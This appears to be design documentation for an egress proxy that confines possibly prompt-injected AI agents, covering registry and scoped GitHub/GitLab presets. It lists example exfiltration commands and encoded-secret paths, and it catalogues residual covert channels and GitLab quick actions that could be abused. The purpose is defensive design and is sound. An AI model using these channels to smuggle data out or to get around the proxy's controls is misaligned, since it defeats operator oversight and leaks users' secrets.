# Service presets

A service preset is one `services:` entry in config.yaml that grants a named
service exactly the egress it needs. Two kinds ship:

- **Registry presets** (`go`, `npm`, `docker`, `ghcr`, `pypi`, `crates`) —
  read-only access to package registries as *restricted hosts*, enforced by
  the rule engine in `registries.py`. No credential.
- **Scoped API presets** (`github`, `gitlab`) — the service's API host is
  *restricted*, not allowlisted: the entry names the repos/orgs (GitHub) or
  projects/groups (GitLab) an agent may touch, and the preset compiles that
  into the same rule engine registry presets use. The API token is also
  brokered — a separate control from the scoping, see "Credential presets"
  below.

```yaml
# config.yaml
services:
  - go
  - npm
  - service: github
    scope:
      repos: [myorg/myrepo, myorg/other]
      orgs:  [myorg-sandbox]           # every repo under this org
    write: true                        # opt in to issue/PR/comment writes
    fake_value: "ghp_0000000000000000000000000000000000fake"
    real_value: "${GITHUB_TOKEN}"      # ${KEY} resolved from secrets_file
  - service: gitlab
    host: gitlab.example.com           # self-hosted: the entry supplies the host
    scope:
      projects: [team/backend]
      groups:   [team/sandbox]
    fake_value: "glpat-00000000000000fake"
    real_value: "${GITLAB_TOKEN}"
```

An entry with `enabled: false` is validated and expanded the same way but
grants nothing: its config (scope, flags, token reference) stays put until
it's switched back on, or temporarily enabled from the TUI or
`POST /services/temp-enable` — an in-memory grant that ends on expiry,
restart, or an explicit toggle. A denied request that a disabled service
would have permitted is logged with that service under `disabled_services`,
and the TUI's `e` key enables it for the selected duration straight from
the denied row.

Presets are descriptors (`services.py`), expanded at config load into the
proxy's existing primitives — the unified `hosts:` policy (unrestricted or
rule-restricted) and credential broker entries. The two enforcement engines
stay separate.

# Registry presets: restricted read-only access to package registries

Agents constantly need to download packages (Go modules, npm packages, container
images). Fully allowlisting a registry host would open exfiltration channels:
POST bodies, free-form URLs and query strings, arbitrary headers. Registry
presets add a third access tier between "fully allowed" and "denied" —
**restricted hosts** — with curated per-registry rules that permit the read-only
download traffic these ecosystems need while structurally closing the channels
that could carry sandbox data out.

## Threat model

The agent is assumed potentially compromised (e.g. by prompt injection). The
question for every field of a "read-only" request is: *can it carry arbitrary
sandbox data to an attacker-readable sink?*

### Channels closed hard

These are structural channels that could carry arbitrary bytes to arbitrary
receivers. They are closed outright:

| Channel | Example attack | Mitigation |
|---|---|---|
| Hostname | `curl https://exfil.attacker.com/…` | Presets pin exact hostnames; anything else stays in the normal allow/deny flow. |
| Path | `GET /v2/x/blobs/<base64(secret)>` | Anchored `fullmatch` patterns with bounded segment lengths and tight character classes; max URL length 4096; `..` and `%2e` rejected; literal `%` only where a rule opts in. |
| Query string | `?q=<secret>` | Per-rule query-param allowlist with per-value patterns; the default is *no query string at all*. This closes e.g. npm search (`/-/v1/search?text=…`). |
| Request headers | `X-Data: <secret>`, `Cookie:` leaking sandbox cookies | Header allowlist (base set + per-preset extras); unknown headers are dropped and their *names* logged; values are length-capped. |
| Request body | npm audit POST carries the full dependency tree; an API write body can carry arbitrary data | Registry presets: no rule sets `allow_body`, so any body is a violation. API presets (`github`/`gitlab`): a body is permitted only on the specific routes `write: true` adds, capped at 64KiB and pinned to `application/json` — see "The body channel is not inspected" below. |
| Method | POST/PUT/DELETE side effects (package upload!) | Per-rule method sets; registry presets are GET/HEAD only, API presets add POST/PATCH/PUT only under `write: true`. |
| GraphQL body | `POST /graphql` addressing an out-of-scope repo via `repository(owner:,name:)`, `viewer`, `search`, or an opaque `node(id:)` global ID | Denied outright; `graphql: true` removes this protection entirely, logged as `service_flag_unscoped` — see "Why `POST /graphql` is denied by default" below. |

Design choice: patterns are **grammar-based, not entropy-based**. Instead of
trying to detect "too much entropy" in a request, each path segment is
constrained to a character class with an explicit length bound. What remains
expressible (package names, versions, digests) is a channel whose only
receivers are the registry operators themselves — see below.

A useful observation about headers: once hostname, path, and query are pinned,
header values can only reach the registry operator (Google, npm Inc., Docker
Inc., GitHub, PSF, the crates.io team), whose request logs are not
attacker-readable. Header scrubbing therefore mainly prevents *accidental*
credential leakage (cookies, tokens) and protocol tricks (`Upgrade:` is not
allowlisted, so no WebSocket), rather than closing an attacker-readable
channel. That is why values are bounded, not normalized.

#### Why `POST /graphql` is denied by default

Every other rule in this document works by pinning the *path*: the repo (or
project) name is a literal in the compiled pattern, so a request for anything
else doesn't match. GraphQL breaks that assumption — the path is always
`POST /graphql`, and the repo identity moves into the request body, which the
rule engine deliberately does not parse (see "The body channel is not
inspected" below). Even if it did, GitHub's GraphQL schema gives several ways
to reach a repo that don't go through a literal owner/name at all:
`repository(owner: "x", name: "y")` reintroduces the literal, but `viewer`,
`search(query: "...")`, and `node(id: "...")` do not — `node` takes an opaque
global ID (a base64 blob with no textual relationship to a repo name) that
can only be resolved back to a repo by asking GitHub itself. There's no
pattern to compile. Scoping GraphQL soundly has to happen at the token — a
fine-grained PAT limited to the same repositories — not at the proxy, which
is exactly what `graphql: true` hands off: the flag adds a `POST /graphql`
route (64KiB body cap, JSON content-type) with no repo constraint at all, and
is logged as `service_flag_unscoped` (service, flag name) every time the
config loads it, same as `unrestricted: true` below.

Practical consequence: the GitHub CLI's `gh pr list`, `gh issue list`, and
similar read commands go through `gh api graphql` under the hood and fail
against a scoped-without-`graphql` service (503, `policy_violation`).
`gh api repos/<owner>/<repo>/pulls` — REST, path-scoped — works against an
in-scope repo.

### Scoping GitHub and GitLab

`github` and `gitlab` are API presets: like registry presets, their host is
*restricted* through `registries.HostRules`, not allowlisted. What's
different is that the rule set isn't fixed at preset-definition time — it's
parameterized by the repos/orgs (GitHub) or projects/groups (GitLab) the
operator names under the entry's `scope:` key, and compiled fresh from that
at config load.

```yaml
- service: github
  scope:
    repos: [myorg/myrepo, myorg/other]   # exact owner/repo
    orgs:  [myorg-sandbox]               # every repo directly under this org
  write: true                            # opt in to issue/PR/comment writes
  graphql: true                          # opt in to POST /graphql (UNSCOPED)
```

`repos` (`owner/repo`, exact match) and `orgs` (owner only, granting every
repo under that owner — GitHub repo paths are always exactly `owner/repo`,
so there's no deeper nesting to bound the way GitLab's `groups` needs to) are
the two `github` scope params; `gitlab` has `projects`
(`namespace[/subgroup...]/project`, up to 10 path segments) and `groups`
(same shape, up to 9 subgroup segments; a group covers every project in it
and in its subgroups, down to GitLab's 20-level nesting limit) plus a
required scalar `host:` naming the self-hosted instance. `write` (both
presets) adds issue/PR/MR/comment POST/PATCH/PUT routes (and, for `gitlab`,
the CI config lint); `graphql` (`github` only) is covered above. At least
one scope param must be supplied — an entry with `scope: {}` or all-empty
lists is rejected the same as a missing `scope:` key.

Every raw value under `scope:` is checked against its param's pattern with
`re.fullmatch`, then run through `registries.literal_alternation` — the one
place operator-supplied text is escaped into regex — before it ever reaches
the rule builder (`_github_rules`/`_gitlab_rules` in `services.py`). Those
builders receive only the escaped, case-insensitive alternation text, never a
raw string, so a preset author can't forget to `re.escape` it. The compiled
rules are ordinary `registries.HostRules`, checked with the identical
guardrails as every other pattern in this codebase (anchored `fullmatch`,
bounded quantifiers, no opaque `/`-matching repeat). An org/group boundary is
enforced explicitly, not just by the character class: `myorg`'s compiled
alternative is `myorg` followed by a literal `/`, so it cannot prefix-match
`myorg-evil/repo`. GitLab project IDs are `%2F`-encoded paths, which needs
`allow_percent: true` per rule; the encoded separator is spelled out as an
explicit `%2[fF]` alternative rather than a free `%` character class, so it
can't be repurposed to smuggle other percent-encoded bytes past the
`%2e`-traversal check.

GitLab also addresses projects by numeric ID (`/api/v4/projects/1901/...`).
For those, the proxy looks up the project's path on the instance with the
entry's own token (`GET /api/v4/projects/1901`) and checks the request as if
it used that path; the request itself goes upstream unchanged. Lookups are
cached for 10 minutes (an unknown ID for 1), so a project moved out of scope
stays reachable for up to 10 minutes. The lookup trusts the same CA bundle
as mitmproxy's default (certifi).

**Why scope is expressed this way (`scope: {repos: [...]}`) instead of
letting an entry carry a hand-written path regex the way a custom `hosts:`
entry can:**

- A hand-rolled path regex fails *open* and silently. `/repos/acme/web/`
  without an explicit boundary also matches `/repos/acme/web-internal` — the
  mistake doesn't show up until it's already too permissive.
- Operator-supplied names need `re.escape`; a per-operator hand-written regex
  has no single place to centralize that (an org literally named `a.b` would
  become an unintended wildcard). `literal_alternation` is that place, and a
  scope param routes every operator string through it uniformly.
- The TUI can prompt "which repos?" (a list of strings) but not "paste a rule
  set" — the latter would push GitHub/GitLab scoping back to hand-editing
  YAML and defeat the service editor.
- GitHub and GitLab's path shapes drift over time. Keeping the rule sets in
  `services.py`, next to `registries.PRESETS`, means one upgrade there fixes
  every operator's config instead of every operator's regex needing a fix.

The raw-rules escape hatch from "Custom restricted hosts" (below) still
applies here: a hand-written `hosts:` entry naming `api.github.com` (or the
GitLab instance host) overrides whatever the preset compiled for that host,
exactly as it would for any preset-managed host. That's the way out when the
built-in scope templates don't express what's needed.

**`unrestricted: true`** is the explicit opt-out from scoping. Every
scopable preset requires exactly one of `scope:` or `unrestricted: true`; an
entry with neither is a hard config-load error, not a warning:

> `services[i] (github) must be scoped: set 'scope:' (available params:
> ['orgs', 'repos']) or 'unrestricted: true' to explicitly opt out of
> scoping`

Setting `scope:` and `unrestricted: true` together is also a hard error —
they're mutually exclusive. With `unrestricted: true`, every host the entry
could otherwise touch (the fixed `api.github.com`, or the operator-supplied
GitLab host, plus the credential host) is granted blanket access — no rule
engine, back to the pre-scoping behavior — and each host grant is logged
individually as a `service_unrestricted` event (`service`, `host`). This is
legitimate when the workflow genuinely needs the token's full reach (e.g. an
agent that has to discover repos it doesn't already know the names of) and
the operator is accepting that trade consciously; the log line is what makes
it an accepted, audited choice rather than a silent gap.

### Residual risks — accepted and logged

These are low-bandwidth semantic sinks that cannot be closed without breaking
the feature. Every allowed request is logged with its full path, so all of them
are auditable after the fact.

1. **Package-name existence oracles.** An attacker can publish a package named
   after data they want to receive (`npm install exfil-a3f9…`) and observe the
   download through public download-count APIs (npm replicate feed, pypistats,
   crates.io download counts, Docker Hub pull counts). Bandwidth: up to ~214
   constrained characters per request, observable with hours-to-days latency at
   coarse granularity. Closing this requires a package-level allowlist (e.g.
   derived from lockfiles) — listed under future hardening.
2. **Go module proxy as a fetch forwarder.** Requesting an attacker-hosted
   module makes proxy.golang.org fetch from the attacker's VCS on a cache miss;
   the attacker's server logs then reveal the requested version string (~100
   semver-charset characters per request).
3. **High-entropy digest fields.** An OCI blob request carries
   `sha256:<64 hex>` — 32 arbitrary bytes. But an unknown digest simply 404s at
   the registry, and pull-count oracles are repository-level, not digest-level,
   so those bytes reach only the registry operator. Digests are constrained to
   exactly `sha256:` + 64 hex characters. The same reasoning applies to signed
   CDN query parameters (Cloudflare/Azure blob URLs), which are registry-issued
   and bounded.
4. **Timing and request-count channels.** Inherent to allowing any network
   access at all.
5. **The body channel is not inspected.** `write: true` and `graphql: true`
   bodies are size-bounded (64KiB) and media-type-pinned (`application/json`)
   — and that is the entire check. Once a write is permitted to an in-scope
   repo, its content is arbitrary: an issue title, a comment body, a
   GraphQL mutation payload can carry anything the agent can produce. Repo
   scoping bounds *which* repos are reachable, not what gets written into
   them, and a public repo — or a private one with external collaborators —
   is a readable sink an attacker only has to watch. On `gitlab`, a comment
   body can also carry quick actions GitLab runs; see #9.
6. **Free-text query values on the `gitlab` preset.** Without `write: true`,
   `glab issue list`'s `search`, `milestone`, `labels` and `not[labels]`
   filters and the milestone `title` lookup still accept short free text:
   up to 255 printable-ASCII characters per value (up to 20 labels per list),
   bounded overall by the 4096-character URL limit. `glab mr list`'s
   `search`, `milestone`, `environment`, `labels` and `not[labels]` filters
   accept the same character set with shorter caps: 100 characters per
   value, 64 per label, up to 10 labels; so do `glab ci list --name` and
   the job name of `glab ci artifact`, and the `stage` and `name` filters
   on a commit's statuses. The branch, tag and protected-branch lists'
   `search` takes a name fragment of up to 100 characters (letters,
   digits, `._/-`, plus `*` for protected branches and an optional `^`/`$`
   anchor for branches and tags). The opaque paging tokens are bounded the
   same way: `page_token` on branches and tags is ref-shaped (up to 250
   characters), and on the tree a 40-character hex object id. Changelog
   `trailer` (up to 64 characters) and `config_file` (a path) are short
   strings of the same kind. The issue list and `issues_statistics` take
   `iteration_title` and `not[iteration_title]` (100 characters each),
   `not[milestone]` (255), `my_reaction_emoji` (an emoji name of up to 64
   lowercase letters, digits and `_+-`), and on the list the keyset
   `cursor`, an opaque urlsafe base64 value of up to 1024 characters; the
   MR list adds `not[milestone]` (100). Project search's `search` takes up
   to 100 characters of the same set plus `"*=<>[]{}|~^$` (never a regex)
   but without `;`: Rack 2 also splits a query on `;`, so a value with both
   `;` and `=` could carry a second, unchecked parameter. A test checks that
   no GitLab query grammar accepts such a value,
   and its `label_name[]` 64; the milestone list's `search` and
   `search_title`, the project `users` search, the environment `name` and
   `search` (3–100), the deployment `environment` filter and the job name
   (`job`) of the artifact routes take up to 100 characters of the same
   set, and label titles in the `labels/{title}` path up to 255. With
   `scope.groups`, the group `issues`, `issues_statistics`,
   `merge_requests` and `milestones` routes take the same free text as
   their project counterparts, and the group `labels` and
   `subgroups`/`descendant_groups` lists add a `search` of up to 100
   characters of the same set. The work item lists (project, and group
   with `scope.groups`) take a `search` of up to 100 characters of the
   same set, `label_name`, `not[label_name]` and `or[label_names]` (255 per
   label, up to 20), `milestone_title` and `not[milestone_title]` (255),
   `status[name]` and custom field names and option values (64), work item
   type names (64, up to 10), `release_tag` (100, ref-shaped),
   `my_reaction_emoji`, and an opaque `cursor` (urlsafe base64, up to 1024
   characters) on the list and on every work item sub-list. The other
   read-only rules only accept ref-, path- and id-shaped values (artifact
   paths, wiki slugs, snippet file paths and release tags included). These values reach the
   GitLab instance's request logs, so a read-only scope is not a zero-write
   channel to whoever can read those logs. Every such request is logged with
   its full query.

7. **Out-of-scope data in `gitlab` issue and MR responses.** GitLab
   builds these entities for the token user, not for the proxy's scope,
   and the proxy can't strip a field from a response. So on the allowed
   issue and MR routes:
   - An issue (list, single issue) embeds its **epic** (id, iid, title, URL,
     group id) whenever the token user can read it. GitLab only requires
     the epic to be in the same organization, so its group may be outside
     the scope.
   - A Service Desk issue's `service_desk_reply_to` is the external
     author's **e-mail address**, in clear if the token user may read
     external e-mails in the project (obfuscated otherwise).
   - A single MR (and `changes`) embeds its **head pipeline**; for an MR
     from a fork, that can be a pipeline of the fork project: its id,
     `ref`, `sha`, `web_url` with the fork's path, and user. The MR list
     names a fork only by `source_project_id` and the head SHA.
   - Rendered HTML resolves references for the token user: `render_html`
     on a single MR (`title_html`, `description_html`) turns a reference
     such as `other/project#5+` into that issue's **title**. With `write:
     true` the agent can put such a reference into an MR description and
     read the title of any issue or MR the token can read. The label
     `description_html` (`with_labels_details`) and the context commits'
     `title_html`/`description_html` are rendered the same way, but their
     source text can't be written through this preset.
   - System notes (and comments) in notes and discussions can name
     another project's path and an issue/MR iid or commit SHA ("mentioned
     in other/project#5", "moved to ..."), never its title; resource
     state events carry the id or SHA of a closing MR or commit, which may
     be elsewhere. GitLab hides such notes only when the token user can't
     read the referenced object.
   - Approval rules (`approval_state`, `approvals`) can name groups
     outside the scope, with their names and descriptions.
   - The group `issues` and `merge_requests` lists (with `scope.groups`)
     carry the same epic, `service_desk_reply_to` and `description_html`
     caveats as the project lists. The group MR list also includes MRs
     **from forks outside the group** that target a project in it; such an
     MR names its source only by `source_project_id` and `source_branch`
     (plus SHAs), as on the project list.
   - Work items: system notes and rendered `title_html` and
     `description_html` carry the same caveats as on issues, and a work
     item's `linked_items` and `development` features give counts that
     include links and MRs in other projects (counts only).

   Scoping the token itself (see below) is what bounds all of these.

8. **Out-of-scope and infrastructure data in `gitlab` CI and project
   responses.** The same applies to these allowed routes (user decision:
   keep them, document the exposure):
   - A pipeline's `trigger_jobs` (and the deprecated `bridges`) embed each
     trigger job's **downstream pipeline**; for a multi-project trigger
     that is a pipeline of another project: its id, `project_id`, `ref`,
     `sha`, `status`, `source` and a `web_url` with that project's path.
     GitLab does no permission check on it.
   - An environment (and with it the environment's deployments) can name
     its Kubernetes **cluster agent**, whose `config_project` (id, name,
     path) may be another project, for example a group-shared agent;
     shown to a token user who may read the agent. No agent tokens.
   - A job (on `jobs`, `jobs/{id}`, `pipelines/{id}/jobs`, and as a
     deployment's `deployable`) names its runner and **runner manager**,
     including the manager's `ip_address`, version and platform: no
     secret, but infrastructure detail.
   - Members: for an **admin** token, or the owner of an enterprise
     group's users, GitLab adds each member's private **e-mail**, and with
     `read_group_saml_identity` their **SAML/SCIM identity** (`extern_uid`);
     owners and admins also see `two_factor_enabled`. `members/all`
     includes users who get access through parent and invited groups; on
     a scoped group (`scope.groups`) that is the membership roster of its
     **ancestor groups and of groups invited into it**, as users with
     their access levels.
   - User-entered URLs come along as data: environment `external_url`,
     release asset link URLs, and whatever job logs, artifacts, test
     reports, wiki pages and snippets contain. Masked CI variables stay
     masked in job logs, but a secret a job writes to a file or echoes
     unmasked is readable through the log and artifact routes.
   - Release milestones, board lists, labels and (with `include_ancestors`)
     milestones and iterations can come from parent groups outside the
     scope.
   - A work item's `milestone`, `iteration` and `labels` features can be
     an ancestor group's: the milestone and iteration come with that
     group's id and a `web_url` with its path. The `custom_fields` feature
     lists the **top-level group's custom field definitions** (names,
     types, select options, applicable types) with the users who created
     and last changed them; `award_emoji` names the path of the group's
     custom-emoji page. A work item's `linked_resources` are Zoom URLs that
     often embed the meeting passcode.

9. **`write: true` on the `gitlab` preset is not limited to comments.**
   The user accepted this so the agent can comment; the proxy does not
   inspect write bodies (residual risk #5), so nothing below is filtered.
   **Leave `write` off when any of it matters.**
   - **Quick actions.** GitLab runs quick actions in every comment: a
     note, a discussion or reply, an edited note, a draft note when it is
     published, the `bulk_publish` summary, and work item notes (and in
     new issue and MR descriptions). Through a comment the agent can
     **merge** an MR (`/merge`; it works when the request carries
     `merge_request_diff_head_sha`, which `POST notes` accepts),
     **approve** it (`/approve`, `/submit_review approve`), **rebase** it
     (`/rebase`), **move** or **clone** an issue into another project
     (`/move`, `/clone`), **link** items in other projects (`/relate`),
     copy another item's labels and milestone (`/copy_metadata`), promote
     or retype an item (`/promote_to`, `/type`), set parents and children
     (`/set_parent`, `/add_child`), add external e-mail participants
     (`/add_email`), and from a work item create a branch and MR
     (`/create_merge_request`, a **repository write**), among others.
     The routes for these actions stay denied; the quick-action path to
     the same effects is open.
   - **Backdating.** `created_at` on notes and discussions sets the
     comment's creation time when the token user is an admin or the
     project/group owner (GitLab ignores it otherwise).
   - **Review state.** `bulk_publish`'s `reviewer_state`:
     `requested_changes` **blocks merging** until cleared; `reviewed`
     clears the token user's own earlier requested-changes, which can
     unblock it. Neither is a formal approval.
   - **Uploads.** `POST uploads` stores any file of up to 10 MiB in the
     project, whether or not an issue or comment ever links it. It
     carries nothing an issue or comment body couldn't, only in binary
     and beyond the 64 KiB JSON cap (user decision). Depending on the
     project's visibility and the instance's settings, anyone with the
     file's URL may be able to read it.
   - **Auto-merge.** Resolving a thread (`PUT discussions/{id}`) on an MR
     that someone already set to auto-merge can make it merge, once the
     last open thread is resolved and the other checks pass.
   - **MR create.** `POST merge_requests` (`glab mr create`) from a fork
     targets the **upstream** project by default, unless the fork has
     "default MR target: this project" (`mr_default_target_self`) set; the
     response then describes an MR in that project. The body's
     `target_project_id` is not inspected either, so it can name any
     project in the fork network the token may create MRs in. Creating an
     MR starts an **MR pipeline** if the target's CI config has MR
     pipeline rules.
   - **Undeclared parameters.** Body parameters are not filtered at all.
     GitLab also reads some it doesn't declare, such as `commit_id` on an
     MR diff thread and `summary` on `add_spent_time`; all of them pass.

Out of scope entirely (unchanged trust model): prompt injection via *response*
content, and compromise of a registry itself.

**The credential itself must also be scoped — this is the other half of the
control, not an optional hardening step.** The proxy's rules stop a token
from being *used* beyond the repos/orgs (or projects/groups) an operator
named, and they produce an audit log entry for every request. They cannot
stop a broadly-scoped token from being valid for more than that — the proxy
only sees the requests it's asked to forward, not what the token could
authorize elsewhere. Issue a GitHub fine-grained personal access token
limited to the selected repositories, or a GitLab project access token
limited to the selected project(s), and use *that* as `real_value`. A
classic GitHub PAT or an instance-wide GitLab token defeats half of what this
feature buys: the proxy-side rules still apply, but a leaked or misdirected
credential is valid for everything the token holder can reach, not just the
repos named in `scope:`.

## How enforcement works

A host can carry several entries: whatever enabled service presets generate
for it, then its hand-written `hosts:` entries, in config order, then the
entries of any temporarily enabled service, plus — while one is active — a
temporary allow (TUI/management API) appended as a final unrestricted
entry. Each entry permits requests on its own terms, and entries
only ever add access; none narrows another. Request evaluation in the proxy:

1. If the request presents the `fake_value` of some entry's swap-mode
   credential (the credential's header carries exactly that value), those
   entries are tried first, in config order. This honors the client's
   explicit ask for authenticated access, so an earlier unauthenticated entry
   covering the same path can't silently shadow the credentialed one.
2. Then every other entry, in config order. An unrestricted entry (no
   `rules:`, or a temporary allow) permits unconditionally — the operator's
   explicit broader grant, and the escape hatch when a preset pattern blocks a
   legitimate workflow. A restricted entry permits if its rules match; only
   the permitting entry's header scrubbing applies (non-allowlisted request
   headers are dropped, names logged, never values).
3. The first entry to permit wins, and the request proceeds with *that*
   entry's credential, if it has one (see "Credentials are bound to entries"
   below).
4. If entries exist but none permits → **503** with `Retry-After: 5` and a body
   explaining the first rejecting entry's violation, identical in shape to the
   pending-approval response below — a human may grant a temporary allow
   moments later, so the client should keep retrying rather than treat this as
   final.
5. No entries at all → 503, pending human approval (existing flow).

### Credentials are bound to entries

A credential is declared on a `hosts:` entry (`credential:`, see the
`credentials` example in `config.default.yaml`) or generated onto one by a
`github`/`gitlab` service, and is brokered only for requests *that entry*
permits. When the permitting entry has no credential, the header of any
credential declared on a sibling entry is stripped before forwarding (logged
as `credential_withheld`, header names only) instead of letting the client's
fake token — or whatever else it put there — through. So an unauthenticated
read-only entry and an authenticated scoped one can share a host (the
`two-entries` example in `config.default.yaml`), and a temporary allow,
permanent allow, or unrestricted `hosts:` entry on a host with a scoped
`github`/`gitlab` service opens the host *without* the token: out-of-scope
requests go upstream unauthenticated, never with the real value.

The client-facing response is deliberately the same for both denial kinds.
Violations remain distinguishable to *operators*: they appear in the deny log
and TUI tagged `type: policy_violation` with a `reason` — an agent POSTing to
npm is exactly what an operator should see — whereas an unconfigured host is
tagged `type: pending_approval`.
Allowed registry requests are logged with a `registry: <preset>` field.

Response side: cookie filtering follows the entry that permitted the request.
Restricted entries strip all `Set-Cookie` headers by default (registries don't
need cookies; they are a session/tracking channel into the sandbox); a custom
`hosts:` entry can set its own `allow_response_cookies`. A temporary allow
keeps the cookie policy of the host's first configured entry.

### Base request-header allowlist

`host`, `accept`, `accept-encoding`, `user-agent`, `connection`,
`content-length`, `range`, `if-none-match`, `if-modified-since`, `te` — with
per-value length caps (256 bytes default; larger for `accept`, `user-agent`,
and `authorization` where declared). Presets that need OCI token auth
(`docker`, `ghcr`) additionally allow `authorization`: those Bearer tokens are
issued by the registry itself seconds earlier over the same constrained
channel, and the token endpoints pin the requested scope to `:pull`, so even a
leaked push credential cannot be exercised through the proxy.

## Presets

| Preset | Hosts | Allows |
|---|---|---|
| `go` | `proxy.golang.org`, `sum.golang.org` | Module list/info/mod/zip, `@latest`, and the checksum DB — including the `/sumdb/…` paths the toolchain fetches *through* the module proxy. |
| `npm` | `registry.npmjs.org` | Packuments (incl. scoped `@scope/name` and the `%2f`-encoded form) and `/-/…tgz` tarballs. |
| `docker` | `registry-1.docker.io`, `auth.docker.io`, `production.cloudflare.docker.com`, `production.cloudfront.docker.com` | `/v2/` ping, manifests, blobs, referrers (OCI 1.1, optional `artifactType` filter), pull-scoped tokens, and the CDN hosts blob GETs redirect to (Cloudflare or CloudFront, varies over time/region). |
| `ghcr` | `ghcr.io`, `pkg-containers.githubusercontent.com` | Pull-scoped tokens, manifests, blobs, and the blob CDN redirect target. |
| `pypi` | `pypi.org`, `files.pythonhosted.org` | Simple index (PEP 503), JSON API (project and per-version), and package files. |
| `crates` | `index.crates.io`, `crates.io`, `static.crates.io` | Sparse index, the API download endpoint, and `.crate` files. |
| `github` | `api.github.com`, scoped to `scope.repos`/`scope.orgs` | Repo metadata, contents, commits, branches, pulls, issues, and git refs/trees/blobs (read-only). `write: true` adds issue/PR/comment POST/PATCH; `graphql: true` adds unscoped `POST /graphql`. |
| `gitlab` | the entry's `host:`, scoped to `scope.projects`/`scope.groups` | The `/api/v4/projects/{id}` equivalent of the above, plus group-level reads for `scope.groups`, read-only unless `write: true`. See [`gitlab` preset: allowed and denied routes by area](#gitlab-preset-allowed-and-denied-routes-by-area) below. |

Rule definitions live in `registries.py` (`PRESETS`) for registry presets and
in `services.py` (`_github_rules`, `_gitlab_rules`) for the API presets; git
history for either is the audit trail for policy changes.

### `gitlab` preset: allowed and denied routes by area

Unless a row says otherwise, a route is relative to
`/api/v4/projects/{id}`, where `{id}` is an in-scope project's
`%2F`-encoded path (or its numeric ID, see "Scoping GitHub and GitLab"),
and is read-only (GET/HEAD). Every query parameter not listed is denied,
and every listed one has a bounded grammar (ref-, path-, id-shaped values,
enums, or the capped free text of residual risk #6). Path segments GitLab
takes as a single segment (file paths, tag names, protected ref names) are
matched only with `%2F` as the separator, never a literal `/` or any other
percent-encoding. The one exception is the file metadata route
`repository/files/{path}`, which predates this table and also accepts a
literal `/`; GitLab has no other GET route under `repository/files/` than
the file, `/raw` and `/blame`, all allowed. Commit SHAs in the path are hex only (4–40 characters).
No DELETE is allowed anywhere. Each area lists what it denies and why;
anything else not listed is denied as well.

#### General

- `GET /api/v4/user`: the token's own user (`glab auth login`/`auth
  status`, `--assignee=@me`). No query.
- The project itself, with `license`, `statistics` and
  `with_custom_attributes` (`glab issue create` fetches it first), and its
  language breakdown (`languages`).

#### Repository and commits

| Route | Query parameters | Notes |
|---|---|---|
| `repository/files/{path}` | `ref` | File metadata and base64 content. |
| `repository/files/{path}/raw` | `ref`, `lfs` | Raw content; with `lfs=true` the LFS object this repo's pointer names, after GitLab checks this project may access it. |
| `repository/files/{path}/blame` | `ref`, `range[start]`, `range[end]` | |
| `repository/tree` | `ref`, `path`, `recursive`, `pagination=keyset`, `page_token` (hex object id), `page`, `per_page` | |
| `repository/blobs/{sha}`, `repository/blobs/{sha}/raw` | — | |
| `repository/commits` | `ref_name`, `since`, `until`, `path`, `author`, `all`, `with_stats`, `first_parent`, `trailers`, `order`, `page`, `per_page` | History, filterable by ref, time range, path and author. |
| `repository/commits/{sha}` | `stats` | |
| `repository/commits/{sha}/diff` | `unidiff`, `page`, `per_page` | |
| `repository/commits/{sha}/refs` | `type` (`branch`, `tag`, `all`), `page`, `per_page` | |
| `repository/commits/{sha}/comments` | `page`, `per_page` | |
| `repository/commits/{sha}/sequence` | `first_parent` | |
| `repository/commits/{sha}/signature` | — | The signer's GPG key id and UID, X.509 certificate or public SSH key, as recorded on the commit. |
| `repository/commits/{sha}/merge_requests` | `state` (`opened`, `closed`, `locked`, `merged`), `page`, `per_page` | MRs targeting this project that contain the commit. An MR from a fork shows its source project only as an id. |
| `repository/commits/{sha}/statuses` | `ref`, `stage`, `name`, `pipeline_id`, `all`, `order_by`, `sort`, `page`, `per_page` | `glab ci status/trace`. GitLab looks `pipeline_id` up among this commit's pipelines only. |
| `repository/commits/{sha}/discussions` (+`/{id}`, `/{id}/notes`, `/{id}/notes/{note_id}`) | `page`, `per_page` on the list | Read only. |
| `repository/compare` | `from`, `to`, `straight`, `unidiff` | Two refs of this project. |
| `repository/changed_paths`, `repository/diff_stats` | `from`, `to` (+ `find_renames` on `changed_paths`), `page`, `per_page` | Behind feature flags GitLab ships disabled; usually 404. |
| `repository/diverging_commits` | `from`, `to`, `max_count` (1–9999) | Behind a disabled-by-default feature flag. GitLab's `max_count=0` means unlimited, so it's denied. |
| `repository/merge_base` | `refs[]` | |
| `repository/branches` | `search` (name fragment with optional `^`/`$`), `sort`, `page_token`, `page`, `per_page` | |
| `repository/branches/{ref}` | — | |
| `repository/tags` | `search`, `order_by`, `sort`, `page_token`, `page`, `per_page` | Tags carry this project's release notes. |
| `repository/tags/{tag}` (+`/signature`) | — | |
| `repository/contributors` | `ref`, `order_by`, `sort`, `page`, `per_page` | Git author names and e-mails with counts, as in the history. |
| `repository/changelog`, `repository/changelog.txt` | `version` (semver), `from` (SHA), `to`, `date`, `trailer`, `config_file`, `config_file_ref` | Preview only; built from this project's config, commits and MRs. |
| `repository/archive`, `repository/archive.{format}` | `sha`, `format`, `path` | Formats: `bz2`, `gz`, `tar`, `tar.bz2`, `tar.gz`, `tb2`, `tbz`, `tbz2`, `tgz`, `zip`. |
| `protected_branches` (+`/{name}`) | `search`, `page`, `per_page` on the list | See the note below. |
| `protected_tags` (+`/{name}`) | `page`, `per_page` on the list | See the note below. |

Protected branches and tags show access levels and the **ids** of the
users, groups and deploy keys a rule names (no key material), and each
level's `access_level_description`, which for such a rule is likely the
user's or group's name or the deploy key's title, so a group outside the
scope that a rule names (an invited or shared group) can show up by name.
The `protected_branches` list also includes rules inherited from the
project's top-level group (`inherited: true`), which may lie outside the
scope. Rule names may contain `*` (wildcard rules such as `release-*` are
looked up by that literal name).

| Denied | Why |
|---|---|
| `from_project_id` on `repository/compare` | Compares against another project's ref, reading its history and diffs. |
| `regex` on `repository/branches` | An arbitrary RE2 expression has no bounded grammar. |
| `exclude_paths`, `ref_type`, `include_lfs_blobs` on `repository/archive` | Not needed; `exclude_paths` would be another free list. |
| `pagination=none` on `repository/tree` | Returns a whole recursive tree unpaged. |
| A non-hex `{sha}` on `blobs/{sha}/raw`, `commits/{sha}/statuses` and commit discussions | GitLab doesn't restrict these segments and passes the value to git as a revision (`HEAD:path` would resolve). The other commit routes are held to hex for consistency. |
| `POST repository/changelog` | Commits the changelog to the repository. |
| `POST statuses/{sha}` | Creating a commit status can create a pipeline. |
| Repository writes: commits, branches, tags, files, cherry-pick, revert; protected branch/tag changes | No repository writes, not even under `write: true`. |
